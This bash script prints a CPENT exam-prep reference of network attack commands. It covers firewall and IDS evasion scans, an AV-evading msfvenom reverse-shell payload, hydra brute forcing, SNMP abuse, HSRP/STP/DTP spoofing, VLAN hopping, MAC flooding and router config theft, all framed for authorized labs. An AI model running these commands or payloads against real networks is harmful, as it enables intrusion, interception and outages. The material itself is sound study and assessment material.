#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - Perimeter Defense Evasion Reference
#
# Usage:
#   ./perimeter_evasion.sh [section]
#
# Sections: firewall | ids | router | switch | all
#
# Maps directly to CPENT v2 blueprint Domain 4:
#   - Techniques to Evaluate Firewall Security Implementations
#   - Techniques to Evaluate IDS Security Implementations
#   - Techniques to Evaluate the Security of Routers
#   - Techniques to Evaluate the Security of Switches
#
# Reference/command guide - most techniques here (VLAN hopping,
# STP root-bridge claim, HSRP/VRRP spoofing) are disruptive to
# live networks. Authorized lab/assessment environments only.
# ============================================================

set -u

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
BLUE='\033[0;34m'; RED='\033[0;31m'; NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "============================================================"
    echo "     CPENT PERIMETER DEFENSE EVASION REFERENCE"
    echo "============================================================"
    echo -e "${NC}"
}

section() { echo -e "\n${GREEN}═══ $1 ═══${NC}\n"; }
cmd()     { echo -e "  ${YELLOW}\$ ${NC}$1"; }
note()    { echo -e "  ${BLUE}[*]${NC} $1"; }
warn()    { echo -e "  ${RED}[!]${NC} $1"; }

show_firewall() {
    section "1. FIREWALL SECURITY EVALUATION"

    note "Rule-set inference via port-state fingerprinting:"
    cmd "nmap -sA -p1-1000 <TARGET>          # ACK scan: filtered vs unfiltered"
    cmd "nmap -sN -p1-1000 <TARGET>          # NULL scan"
    cmd "nmap -sF -p1-1000 <TARGET>          # FIN scan"
    cmd "nmap -sX -p1-1000 <TARGET>          # Xmas scan"
    note "  Stateless firewalls often let NULL/FIN/Xmas through -"
    note "  compare results against a normal -sS scan to map rules."
    echo
    note "Fragmentation bypass (already in cheatsheet, restated here"
    note "for Domain 4 completeness):"
    cmd "nmap -f -sS <TARGET>                # 8-byte IP fragments"
    cmd "nmap --mtu 16 <TARGET>              # custom fragment size"
    echo
    note "Source port / trusted-port spoofing:"
    cmd "nmap -g 53 <TARGET>                 # spoof source port 53 (DNS)"
    cmd "nmap --source-port 88 <TARGET>      # spoof source port 88 (Kerberos)"
    echo
    note "Egress filtering discovery (which outbound ports survive):"
    cmd "for p in 21 22 25 53 80 443 8080; do nc -zv -w2 <KALI_IP> \$p; done"
    note "  Run listeners on each port on Kali, trigger a callback from"
    note "  the target for each, see which one actually connects back."
    echo
    note "Firewall rule confusion via decoys (see IDS section - decoys"
    note "also degrade simple firewall/IPS logging correlation)."
}

show_ids() {
    section "2. IDS/IPS SECURITY EVALUATION"

    note "Decoy scanning - blend real scan traffic with spoofed IPs:"
    cmd "nmap -D RND:10 <TARGET>"
    cmd "nmap -D 10.10.10.1,ME,10.10.10.2,10.10.10.3 <TARGET>"
    echo
    note "Timing evasion - slow scans to stay under signature/threshold"
    note "detection windows:"
    cmd "nmap -T1 <TARGET>                   # paranoid (very slow)"
    cmd "nmap -T2 <TARGET>                   # sneaky"
    cmd "nmap --scan-delay 5s <TARGET>       # explicit delay between probes"
    echo
    note "Idle/zombie scan - fully blind, uses a third host's IP-ID:"
    cmd "nmap -sI <ZOMBIE_IP>:<ZOMBIE_PORT> <TARGET>"
    note "  Requires a zombie host with predictable, incremental IPIDs."
    echo
    note "Signature evasion for web IDS/WAF (payload obfuscation):"
    cmd "sqlmap -u '<URL>' --tamper=space2comment,charencode,randomcase"
    cmd "sqlmap -u '<URL>' --random-agent --delay=2 --tamper=between"
    echo
    note "Payload encoding to dodge network-based signature IDS on"
    note "shellcode/exe delivery:"
    cmd "msfvenom -p windows/shell_reverse_tcp LHOST=<IP> LPORT=443 -e x86/shikata_ga_nai -i 5 -f exe -o payload.exe"
    note "  See also: ./modules/exploits/av_evasion.sh"
    echo
    note "Alert-volume distraction: run a loud, obvious low-value scan"
    note "from a secondary source while the real probe runs quietly -"
    note "only in engagements where ROE explicitly permits deception."
}

show_router() {
    section "3. ROUTER SECURITY EVALUATION"

    note "Default credential & management-plane exposure:"
    cmd "nmap -p 23,80,443,161,830 --open <TARGET>   # telnet/http/https/SNMP/NETCONF"
    cmd "hydra -L users.txt -P pass.txt <TARGET> telnet"
    cmd "hydra -L users.txt -P pass.txt <TARGET> http-get"
    echo
    note "SNMP community string abuse (frequently forgotten on routers):"
    cmd "onesixtyone -c community.txt <TARGET>"
    cmd "snmpwalk -c public -v1 <TARGET>"
    cmd "snmpwalk -c public -v2c <TARGET> 1.3.6.1.2.1.1    # sysDescr, running config leaks"
    note "  See also: ./modules/services/snmp_exploit.sh"
    echo
    note "Routing protocol injection (only if ROE covers active"
    note "network-layer attacks - highly disruptive):"
    cmd "loki                                   # GUI tool: OSPF/EIGRP/BGP/HSRP/VRRP injection"
    cmd "scapy   # craft raw OSPF Hello / EIGRP Hello packets manually if loki unavailable"
    echo
    note "HSRP / VRRP first-hop redundancy spoofing (become the active"
    note "gateway, MITM all traffic that egresses the segment):"
    cmd "yersinia hsrp -attack 0                 # become active router"
    cmd "loki   # HSRPv1/v2, VRRP modules with priority spoofing"
    warn "  Becoming the active FHRP router can black-hole all traffic"
    warn "  on the segment if misconfigured - lab/ROE-approved only."
    echo
    note "IOS config / TFTP backup harvesting (misconfigured devices"
    note "sometimes expose running-config over TFTP or HTTP):"
    cmd "tftp <ROUTER_IP> -c get running-config"
    cmd "curl http://<ROUTER_IP>/level/15/exec/-/show/running-config/CR"
}

show_switch() {
    section "4. SWITCH SECURITY EVALUATION"

    note "CDP/LLDP reconnaissance (leaks device model, IOS version,"
    note "management VLAN, neighboring device names):"
    cmd "wireshark -k -i eth0 -Y cdp             # passive capture"
    cmd "yersinia cdp -attack 0                  # CDP flooding / spoofed neighbor"
    echo
    note "DTP (Dynamic Trunking Protocol) abuse - trick a port into"
    note "trunk mode to gain access to ALL VLANs:"
    cmd "yersinia dtp -attack 0                  # negotiate trunk via DTP"
    note "  Once trunked, tag traffic for any VLAN with 802.1Q:"
    cmd "modprobe 8021q"
    cmd "vconfig add eth0 <VLAN_ID>"
    cmd "dhclient eth0.<VLAN_ID>"
    echo
    note "VLAN hopping via double-tagging (works on native-VLAN"
    note "trunk ports even without DTP negotiation, one-way only):"
    cmd "scapy"
    echo '    pkt = Ether()/Dot1Q(vlan=<NATIVE_VLAN>)/Dot1Q(vlan=<TARGET_VLAN>)/IP(dst="<TARGET_IP>")/ICMP()'
    echo '    sendp(pkt, iface="eth0")'
    echo
    note "STP manipulation - claim root bridge to force traffic through"
    note "your host (enables passive MITM of inter-switch traffic):"
    cmd "yersinia stp -attack 4                  # claim root role"
    warn "  Topology Change Notifications can cause brief network-wide"
    warn "  outages - lab/ROE-approved only, never on a live exam range"
    warn "  unless the range explicitly models this attack."
    echo
    note "CAM table overflow / MAC flooding (forces switch into"
    note "fail-open hub mode, exposing all traffic to your port):"
    cmd "macof -i eth0                           # flood random source MACs"
    cmd "wireshark -k -i eth0                    # capture the resulting broadcast traffic"
    echo
    note "Port-security / 802.1X bypass:"
    cmd "macchanger -m <AUTHORIZED_MAC> eth0      # clone an authorized MAC"
    note "  For 802.1X: look for a hub/VoIP phone daisy-chain point that"
    note "  bridges an authenticated session (bypass via a small switch"
    note "  between the phone and the wall jack in physical assessments)."
}

usage() {
    banner
    echo "Usage: $0 [section]"
    echo
    echo "Sections:"
    echo "  firewall   Firewall rule inference & bypass techniques"
    echo "  ids        IDS/IPS evasion (decoys, timing, signature dodge)"
    echo "  router     Router security evaluation (SNMP, FHRP, routing)"
    echo "  switch     Switch security evaluation (VLAN hop, STP, CAM)"
    echo "  all        Print everything"
    echo
}

main() {
    banner
    case "${1:-all}" in
        firewall) show_firewall ;;
        ids)      show_ids ;;
        router)   show_router ;;
        switch)   show_switch ;;
        all)
            show_firewall; show_ids; show_router; show_switch
            ;;
        *) usage; exit 1 ;;
    esac
}

main "$@"
